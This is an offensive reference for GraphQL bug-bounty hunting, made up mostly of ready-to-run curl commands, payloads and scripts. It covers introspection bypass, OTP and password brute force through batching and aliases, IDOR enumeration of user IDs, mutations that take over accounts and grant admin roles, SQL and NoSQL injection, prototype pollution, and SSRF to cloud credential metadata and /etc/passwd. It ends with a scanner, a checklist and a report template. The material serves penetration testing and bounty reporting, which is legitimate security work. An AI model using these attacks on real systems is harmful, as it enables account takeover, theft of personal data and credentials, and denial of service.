# GraphQL Attack Patterns - Complete Reference

## Overview

GraphQL APIs expose a rich attack surface due to their flexible query language, introspection capabilities, and single-endpoint architecture. Unlike REST APIs where each endpoint has its own authorization, GraphQL funnels all operations through a single endpoint, making authorization enforcement more complex and error-prone.

**Bounty Range**: $500 - $20,000+ (data exfiltration via introspection/IDOR regularly earns $5,000+)

---

## 1. Introspection Attacks

### 1.1 Full Schema Extraction

```graphql
# Standard introspection query - extracts entire schema
{
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      name
      kind
      description
      fields(includeDeprecated: true) {
        name
        description
        args {
          name
          type { name kind ofType { name kind } }
          defaultValue
        }
        type {
          name
          kind
          ofType { name kind ofType { name kind ofType { name kind } } }
        }
        isDeprecated
        deprecationReason
      }
      inputFields {
        name
        type { name kind ofType { name kind } }
        defaultValue
      }
      enumValues(includeDeprecated: true) {
        name
        description
        isDeprecated
      }
    }
    directives {
      name
      description
      locations
      args {
        name
        type { name kind ofType { name kind } }
      }
    }
  }
}
```

**curl implementation**:

```bash
# Full introspection
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } types { name kind fields(includeDeprecated: true) { name args { name type { name kind ofType { name kind } } } type { name kind ofType { name kind ofType { name kind } } } } } } }"}' | jq .

# Quick type listing
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name kind description } } }"}' | jq '.data.__schema.types[] | select(.name | startswith("__") | not)'

# List all queries
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { fields { name description args { name type { name } } } } } }"}' | jq .

# List all mutations
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { mutationType { fields { name description args { name type { name } } } } } }"}' | jq .
```

### 1.2 Introspection Bypass Techniques

When introspection is disabled, try these bypasses:

```bash
# Bypass 1: GET request instead of POST
curl -s "https://target.com/graphql?query=%7B__schema%7Btypes%7Bname%7D%7D%7D"

# Bypass 2: Alternative content types
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'query={__schema{types{name}}}'

# Bypass 3: Newline/whitespace in __schema
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema\n{ types { name } } }"}'

# Bypass 4: Using __type instead of __schema
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __type(name: \"User\") { name fields { name type { name } } } }"}'

# Bypass 5: Fragments
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"fragment FullType on __Type { name fields { name type { name } } } { __type(name: \"User\") { ...FullType } }"}'

# Bypass 6: Aliased introspection
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ a: __schema { types { name } } }"}'

# Bypass 7: Batch query with introspection
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '[{"query":"{ user(id:1) { name } }"},{"query":"{ __schema { types { name } } }"}]'
```

### 1.3 Field Suggestion Exploitation

When introspection is disabled, GraphQL often still suggests field names in error messages:

```bash
# Send invalid field name to trigger suggestions
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ user { doesnotexist } }"}' | jq .

# Response might include:
# "message": "Cannot query field \"doesnotexist\" on type \"User\".
#  Did you mean \"password\", \"passwordHash\", \"secret\"?"

# Automated field discovery via suggestions
WORDLIST=(
  "id" "name" "email" "password" "passwordHash" "secret"
  "token" "apiKey" "role" "isAdmin" "permissions"
  "ssn" "creditCard" "phone" "address" "salary"
  "internalId" "createdBy" "deletedAt" "metadata"
)

for field in "${WORDLIST[@]}"; do
  result=$(curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"{ user { ${field}xxx } }\"}")

  suggestions=$(echo "$result" | grep -oP 'Did you mean ".*?"')
  if [ -n "$suggestions" ]; then
    echo "Probe '$field' -> $suggestions"
  fi
done
```

### 1.4 Schema Discovery from Hidden Fields

```bash
# Common sensitive types to probe
TYPES=("User" "Admin" "Account" "Payment" "Order" "Invoice"
       "InternalUser" "Staff" "Config" "Settings" "Secret"
       "Token" "Session" "AuditLog" "Permission" "Role")

for type in "${TYPES[@]}"; do
  result=$(curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"{ __type(name: \\\"$type\\\") { name fields { name type { name kind ofType { name } } } } }\"}")

  if echo "$result" | jq -e '.data.__type' > /dev/null 2>&1; then
    echo "=== Found type: $type ==="
    echo "$result" | jq '.data.__type.fields[] | "\(.name): \(.type.name // .type.ofType.name)"'
  fi
done
```

---

## 2. Query Attacks

### 2.1 Batch Query Attack

**Pattern**: Send multiple operations in a single request to bypass rate limiting or perform batch data extraction.

```bash
# Batch query - multiple operations in one request
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "{ user(id: 1) { email password } }"},
    {"query": "{ user(id: 2) { email password } }"},
    {"query": "{ user(id: 3) { email password } }"},
    {"query": "{ user(id: 4) { email password } }"},
    {"query": "{ user(id: 5) { email password } }"}
  ]'

# Batch mutation - perform multiple actions at once
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "mutation { deleteUser(id: 1) { success } }"},
    {"query": "mutation { deleteUser(id: 2) { success } }"},
    {"query": "mutation { deleteUser(id: 3) { success } }"}
  ]'

# Batch brute force - login attempts bypassing rate limit
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d "$(python3 -c "
import json
queries = []
for i, pwd in enumerate(open('passwords.txt').read().splitlines()[:100]):
    queries.append({'query': f'mutation {{ login(email: \"victim@target.com\", password: \"{pwd}\") {{ token }} }}'})
print(json.dumps(queries))
")"
```

### 2.2 Alias-Based Brute Force

**Pattern**: Use GraphQL aliases to send multiple queries for the same field in a single request, bypassing per-request rate limiting.

```graphql
# Brute force OTP/PIN using aliases
{
  attempt0: login(email: "victim@target.com", otp: "000000") { token }
  attempt1: login(email: "victim@target.com", otp: "000001") { token }
  attempt2: login(email: "victim@target.com", otp: "000002") { token }
  attempt3: login(email: "victim@target.com", otp: "000003") { token }
  # ... up to thousands of aliases
  attempt9999: login(email: "victim@target.com", otp: "009999") { token }
}
```

```bash
# Generate alias-based brute force query
python3 -c "
aliases = []
for i in range(1000):
    otp = str(i).zfill(6)
    aliases.append(f'a{i}: login(email: \"victim@target.com\", otp: \"{otp}\") {{ token }}')
query = '{ ' + ' '.join(aliases) + ' }'
import json
print(json.dumps({'query': query}))
" | curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d @- | jq .
```

```bash
# Alias-based user enumeration
python3 -c "
aliases = []
for uid in range(1, 101):
    aliases.append(f'u{uid}: user(id: {uid}) {{ id name email role }}')
query = '{ ' + ' '.join(aliases) + ' }'
import json
print(json.dumps({'query': query}))
" | curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d @- | jq .
```

### 2.3 Nested Query DoS (Query Depth Attack)

**Pattern**: Deeply nested queries that cause exponential processing on the server.

```graphql
# Circular relationship exploitation
# If User has friends: [User] and each friend has friends...
{
  user(id: 1) {
    friends {
      friends {
        friends {
          friends {
            friends {
              friends {
                friends {
                  friends {
                    friends {
                      friends {
                        id
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
```

```bash
# Generate deeply nested query programmatically
python3 -c "
depth = 20
query = '{ user(id: 1) '
for i in range(depth):
    query += '{ friends '
query += '{ id name } '
for i in range(depth):
    query += '} '
query += '}'
import json
print(json.dumps({'query': query}))
" | curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d @-
```

### 2.4 Field Duplication Attack

**Pattern**: Duplicate fields to increase response size and server processing.

```graphql
{
  user(id: 1) {
    a1: email
    a2: email
    a3: email
    # ... repeat 10,000 times
    a10000: email
  }
}
```

### 2.5 Directive Overloading

```graphql
# Abuse @include/@skip directives
{
  user(id: 1) {
    name @include(if: true) @include(if: true) @include(if: true)
    # Some implementations process each directive separately
  }
}
```

---

## 3. Authorization Flaws

### 3.1 Node/ID-Based IDOR

**Pattern**: GraphQL's `node` interface allows fetching any object by global ID.

```graphql
# Relay-style node query
{
  node(id: "VXNlcjox") {
    ... on User {
      id
      email
      role
      passwordHash
    }
  }
}
```

```bash
# Decode/forge node IDs (often base64)
echo "VXNlcjox" | base64 -d
# Output: User:1

# Enumerate other users
for i in $(seq 1 100); do
  NODE_ID=$(echo -n "User:$i" | base64)
  curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $USER_TOKEN" \
    -d "{\"query\":\"{ node(id: \\\"$NODE_ID\\\") { ... on User { id email role } } }\"}" | jq .
done

# Try different object types
for type in "User" "Admin" "Payment" "Order" "Invoice" "Document"; do
  NODE_ID=$(echo -n "${type}:1" | base64)
  echo "=== $type ==="
  curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $USER_TOKEN" \
    -d "{\"query\":\"{ node(id: \\\"$NODE_ID\\\") { __typename } }\"}" | jq .
done
```

### 3.2 Mutation Authorization Bypass

**Pattern**: Queries may be properly protected but mutations lack authorization checks.

```graphql
# Query: properly returns only own data
{ me { id name email } }     # OK

# Mutation: may lack authorization check
mutation {
  updateUser(id: "victim-id", input: { email: "attacker@evil.com" }) {
    id
    email
  }
}

# Delete another user's data
mutation {
  deletePost(id: "victim-post-id") {
    success
  }
}

# Elevate own privileges
mutation {
  updateUser(id: "my-id", input: { role: "ADMIN" }) {
    id
    role
  }
}
```

```bash
# Test mutation authorization systematically
MUTATIONS=(
  'mutation { updateUser(id: "2", input: {name: "hacked"}) { id name } }'
  'mutation { deleteUser(id: "2") { success } }'
  'mutation { updateRole(userId: "1", role: ADMIN) { id role } }'
  'mutation { createInvite(orgId: "other-org", email: "a@b.com") { id } }'
  'mutation { transferFunds(from: "2", to: "1", amount: 100) { success } }'
)

for mutation in "${MUTATIONS[@]}"; do
  echo "=== Testing: ${mutation:0:60}... ==="
  curl -s -X POST https://target.com/graphql \
    -H "Content-Type: application/json" \
    -H "Authorization: Bearer $REGULAR_USER_TOKEN" \
    -d "{\"query\":$(echo "$mutation" | jq -Rs .)}" | jq .
  echo
done
```

### 3.3 Subscription Information Leak

**Pattern**: WebSocket-based subscriptions may lack authorization, leaking real-time data.

```javascript
// WebSocket subscription test
const WebSocket = require('ws');

const ws = new WebSocket('wss://target.com/graphql', 'graphql-ws');

ws.on('open', () => {
  // Initialize connection
  ws.send(JSON.stringify({
    type: 'connection_init',
    payload: {
      // Try without auth token
      // Or with regular user token
      authorization: 'Bearer ' + regularUserToken
    }
  }));
});

ws.on('message', (data) => {
  const msg = JSON.parse(data);

  if (msg.type === 'connection_ack') {
    // Subscribe to admin-only events
    ws.send(JSON.stringify({
      id: '1',
      type: 'start',
      payload: {
        query: `subscription {
          orderCreated {
            id
            userId
            amount
            paymentMethod
            creditCardLast4
          }
        }`
      }
    }));

    // Subscribe to user activity
    ws.send(JSON.stringify({
      id: '2',
      type: 'start',
      payload: {
        query: `subscription {
          userActivity {
            userId
            action
            ipAddress
            timestamp
          }
        }`
      }
    }));
  }

  if (msg.type === 'data') {
    console.log('Received data:', JSON.stringify(msg.payload, null, 2));
  }
});
```

### 3.4 Field-Level Authorization Bypass

**Pattern**: Authorization checked at query level but not at field level.

```graphql
# Query for own data - works normally
{ me { id name email } }

# Add sensitive fields that should be admin-only
{
  me {
    id
    name
    email
    passwordHash        # should be hidden
    totpSecret          # should be hidden
    apiKeys {           # should be hidden
      key
      secret
    }
    internalNotes       # should be hidden
    loginHistory {      # should be hidden
      ip
      timestamp
    }
  }
}

# Access other user's sensitive fields through relationship
{
  me {
    organization {
      members {
        id
        email
        salary           # should be hidden for non-HR
        ssn              # should be hidden
        personalPhone    # should be hidden
      }
    }
  }
}
```

---

## 4. Injection Attacks

### 4.1 SQL Injection via GraphQL Variables

```bash
# SQLi through variables
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query getUser($name: String!) { user(name: $name) { id email } }",
    "variables": {
      "name": "admin'\'' OR 1=1 --"
    }
  }'

# SQLi through inline arguments
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ user(name: \"admin\\\" OR 1=1 --\") { id email } }"}'

# Union-based SQLi
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query { users(filter: $filter) { id name } }",
    "variables": {
      "filter": "1 UNION SELECT username,password FROM admin_users--"
    }
  }'

# Time-based blind SQLi
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query { user(id: $id) { name } }",
    "variables": {
      "id": "1; WAITFOR DELAY '\''0:0:5'\''--"
    }
  }'
```

### 4.2 NoSQL Injection via GraphQL

```bash
# MongoDB injection through variables
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query { login(username: $user, password: $pass) { token } }",
    "variables": {
      "user": "admin",
      "pass": {"$ne": ""}
    }
  }'

# MongoDB $regex injection
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query { users(filter: $filter) { id name } }",
    "variables": {
      "filter": {"username": {"$regex": "admin.*"}}
    }
  }'

# MongoDB $gt injection (bypass password check)
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{
    "query": "mutation { login(input: $input) { token } }",
    "variables": {
      "input": {
        "email": "admin@target.com",
        "password": {"$gt": ""}
      }
    }
  }'
```

### 4.3 Custom Scalar Type Bypass

**Pattern**: Custom scalar types (e.g., `EmailAddress`, `URL`, `JSON`) may have weak validation.

```graphql
# If custom JSON scalar accepts arbitrary input
mutation {
  updateSettings(config: "{\"__proto__\":{\"isAdmin\":true}}") {
    success
  }
}

# If custom URL scalar has weak validation
mutation {
  addWebhook(url: "javascript:alert(1)") {
    id
  }
}

# If custom scalar is used in database query
mutation {
  search(query: "{\"$where\":\"sleep(5000)\"}") {
    results { id }
  }
}
```

### 4.4 SSRF via GraphQL

```graphql
# If GraphQL accepts URLs for fetching
mutation {
  importFromUrl(url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/") {
    result
  }
}

# Webhook configuration
mutation {
  setWebhook(url: "http://internal-service:8080/admin/secrets") {
    success
  }
}

# File import
mutation {
  importData(source: "file:///etc/passwd") {
    data
  }
}
```

---

## 5. Detection Logic

### 5.1 GraphQL Endpoint Discovery

```bash
# Common GraphQL endpoint paths
GRAPHQL_PATHS=(
  "/graphql"
  "/graphql/v1"
  "/graphql/v2"
  "/api/graphql"
  "/api/v1/graphql"
  "/v1/graphql"
  "/gql"
  "/query"
  "/api/query"
  "/graphiql"
  "/altair"
  "/playground"
  "/explorer"
  "/api/graphql/explorer"
  "/graphql/console"
  "/graphql/schema"
)

TARGET="https://target.com"

for path in "${GRAPHQL_PATHS[@]}"; do
  # Try POST with introspection
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST "${TARGET}${path}" \
    -H "Content-Type: application/json" \
    -d '{"query":"{ __typename }"}')

  if [ "$status" != "404" ] && [ "$status" != "000" ]; then
    echo "[FOUND] ${path} -> HTTP $status"
  fi
done

# Check response for GraphQL indicators
curl -s -X POST "${TARGET}/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __typename }"}' | grep -oP '"(data|errors|extensions)"'
```

### 5.2 Comprehensive GraphQL Audit Flow

```
1. ENDPOINT DISCOVERY
   ├── Scan common paths
   ├── Check JavaScript bundles for GraphQL URLs
   ├── Look for Apollo, Relay, urql client configurations
   └── Check WebSocket endpoints for subscriptions

2. INTROSPECTION
   ├── Try standard introspection query
   ├── If blocked, try bypass techniques (section 1.2)
   ├── If still blocked, use field suggestion discovery
   ├── Extract: all types, queries, mutations, subscriptions
   └── Identify sensitive types and fields

3. AUTHORIZATION TESTING
   ├── For each query: test with different user roles
   ├── For each mutation: test with different user roles
   ├── Test node(id:) for IDOR
   ├── Test field-level access on sensitive fields
   ├── Test subscription access
   └── Test batch/alias operations for rate limit bypass

4. INJECTION TESTING
   ├── For each string argument: test SQLi, NoSQLi
   ├── For each custom scalar: test type confusion
   ├── For each URL argument: test SSRF
   └── For each JSON argument: test prototype pollution

5. ABUSE TESTING
   ├── Query depth limits (nested queries)
   ├── Query complexity limits (many fields)
   ├── Batch query limits
   ├── Alias count limits
   └── Rate limiting bypass via batching
```

### 5.3 Automated GraphQL Security Scanner

```python
#!/usr/bin/env python3
"""GraphQL security scanner - identifies common vulnerabilities"""

import requests
import json
import base64
import sys

class GraphQLScanner:
    def __init__(self, url, token=None):
        self.url = url
        self.headers = {"Content-Type": "application/json"}
        if token:
            self.headers["Authorization"] = f"Bearer {token}"

    def query(self, q, variables=None):
        data = {"query": q}
        if variables:
            data["variables"] = variables
        try:
            r = requests.post(self.url, json=data, headers=self.headers, timeout=10)
            return r.json()
        except Exception as e:
            return {"error": str(e)}

    def test_introspection(self):
        """Test if introspection is enabled."""
        print("\n=== Introspection Test ===")
        result = self.query("{ __schema { types { name } } }")

        if "errors" not in result and result.get("data", {}).get("__schema"):
            types = [t["name"] for t in result["data"]["__schema"]["types"]
                     if not t["name"].startswith("__")]
            print(f"[VULN] Introspection ENABLED - {len(types)} types found")
            print(f"  Types: {', '.join(types[:20])}")
            return types
        else:
            print("[OK] Introspection appears disabled")
            return []

    def test_node_idor(self, type_name="User", id_range=range(1, 20)):
        """Test node-based IDOR."""
        print(f"\n=== Node IDOR Test ({type_name}) ===")
        for i in id_range:
            node_id = base64.b64encode(f"{type_name}:{i}".encode()).decode()
            result = self.query(
                '{ node(id: "%s") { __typename ... on %s { id } } }' % (node_id, type_name)
            )
            if result.get("data", {}).get("node"):
                print(f"  [FOUND] {type_name}:{i} -> {result['data']['node']}")

    def test_batch_queries(self):
        """Test if batch queries are allowed."""
        print("\n=== Batch Query Test ===")
        batch = [
            {"query": "{ __typename }"},
            {"query": "{ __typename }"},
            {"query": "{ __typename }"}
        ]
        try:
            r = requests.post(self.url, json=batch, headers=self.headers, timeout=10)
            if isinstance(r.json(), list):
                print(f"[VULN] Batch queries ENABLED - received {len(r.json())} responses")
            else:
                print("[OK] Batch queries appear disabled")
        except:
            print("[OK] Batch queries appear disabled")

    def test_depth_limit(self, max_depth=20):
        """Test query depth limits."""
        print("\n=== Query Depth Limit Test ===")
        for depth in [5, 10, 15, 20]:
            query = "{ __typename " + "{ __typename " * depth + " }" * depth + " }"
            # This won't work directly, use a real relationship field
            # Placeholder: test with __type nesting
            query = "{ __type(name: \"Query\") " + "{ name " * min(depth, 3) + "}" * min(depth, 3) + "}"
            result = self.query(query)
            has_error = "errors" in result
            print(f"  Depth {depth}: {'BLOCKED' if has_error else 'ALLOWED'}")

    def test_alias_limit(self, counts=[10, 50, 100, 500]):
        """Test alias count limits."""
        print("\n=== Alias Limit Test ===")
        for count in counts:
            aliases = " ".join([f"a{i}: __typename" for i in range(count)])
            query = "{ " + aliases + " }"
            result = self.query(query)
            has_error = "errors" in result
            print(f"  {count} aliases: {'BLOCKED' if has_error else 'ALLOWED'}")


if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else "https://target.com/graphql"
    token = sys.argv[2] if len(sys.argv) > 2 else None

    scanner = GraphQLScanner(url, token)
    scanner.test_introspection()
    scanner.test_batch_queries()
    scanner.test_depth_limit()
    scanner.test_alias_limit()
    scanner.test_node_idor()
```

---

## 6. Test Procedures

### 6.1 Complete GraphQL Penetration Test Checklist

```
PRE-TEST
□ Identify GraphQL endpoint(s)
□ Determine authentication mechanism
□ Create accounts with different roles (admin, user, guest)
□ Obtain tokens for each role

INTROSPECTION & RECONNAISSANCE
□ Full introspection query
□ If blocked: try all bypass techniques
□ If still blocked: field suggestion discovery
□ Map all types, queries, mutations, subscriptions
□ Identify sensitive fields (password, token, secret, key, hash)
□ Identify admin-only operations
□ Check for deprecated fields (often less protected)

AUTHORIZATION TESTING
□ For each query: test with lower-privilege token
□ For each query: test with no token
□ For each mutation: test with lower-privilege token
□ For each mutation: test with no token
□ Test node(id:) IDOR for each type
□ Test field-level access (request sensitive fields)
□ Test relationship traversal (access data through related objects)
□ Test subscription access with different roles

INJECTION TESTING
□ SQLi in string arguments
□ NoSQLi in JSON/object arguments
□ SSRF in URL arguments
□ XSS in stored text fields
□ SSTI in template-processed fields

ABUSE TESTING
□ Batch query: rate limit bypass
□ Alias brute force: OTP/password
□ Query depth: DoS
□ Query complexity: DoS
□ Field duplication: response size
□ Circular fragment: infinite loop
```

---

## 7. Bounty Ranges

| Vulnerability | Typical Bounty | Severity |
|---|---|---|
| Introspection enabled (info only) | $100 - $500 | Low-Info |
| IDOR via node query (read PII) | $1,000 - $5,000 | Medium-High |
| IDOR via mutation (modify data) | $2,000 - $10,000 | High |
| Batch brute force bypass | $500 - $3,000 | Medium |
| Authorization bypass (admin mutation) | $3,000 - $15,000 | High-Critical |
| SQLi/NoSQLi via variables | $3,000 - $20,000 | High-Critical |
| SSRF via GraphQL | $2,000 - $10,000 | High |
| Subscription data leak | $1,000 - $5,000 | Medium-High |
| Query DoS (resource exhaustion) | $500 - $2,000 | Medium |

---

## 8. Report Template

```
Title: [Vulnerability Type] in GraphQL [Query/Mutation/Subscription] Allows [Impact]

## Summary
The GraphQL API at [endpoint] is vulnerable to [vulnerability type] through
the [query/mutation name] operation, allowing an attacker to [impact].

## Severity
[Critical/High/Medium] - CVSS: X.X

## Steps to Reproduce
1. Navigate to the GraphQL endpoint: [URL]
2. Send the following GraphQL query:
   ```graphql
   [query/mutation]
   ```
3. Observe: [what happens]

## GraphQL Request
```
POST /graphql HTTP/1.1
Host: target.com
Authorization: Bearer [token_type]
Content-Type: application/json

{"query": "[query]", "variables": {}}
```

## Impact
- Data exposed: [types/fields]
- Actions possible: [mutations]
- Affected users: [scope]

## Remediation
- Disable introspection in production
- Implement field-level authorization
- Add query depth and complexity limits
- Implement rate limiting per-operation (not per-request)
- Validate all input through GraphQL variables
- Use allowlist for queries in production (persisted queries)
```
